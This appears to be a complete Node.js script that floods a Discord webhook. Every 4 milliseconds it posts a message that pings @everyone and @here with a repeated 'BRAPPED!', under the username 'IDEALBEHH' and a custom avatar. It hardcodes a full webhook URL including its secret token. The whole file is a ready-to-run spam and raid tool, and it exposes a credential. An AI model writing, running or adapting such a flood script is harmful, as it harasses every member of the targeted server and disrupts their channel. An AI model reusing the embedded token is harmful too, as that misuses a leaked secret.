let { Webhook } = require("discord-webhook-node");
let hook = new Webhook("https://discord.com/api/webhooks/1485706395507494954/oFS9mkVfGYeLQ0zcZisWoj3qwo58IkAC_Mg7IoHf8nttexk2NFQ96J9ypi-kyWCg4IZt", {
    throwErrors: false
});
setInterval(() => {
hook.setAvatar("https://files.catbox.moe/r3nlzv.png");
hook.setUsername("IDEALBEHH");
hook.send("@everyone @here # BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED! BRAPPED!")
}, 4)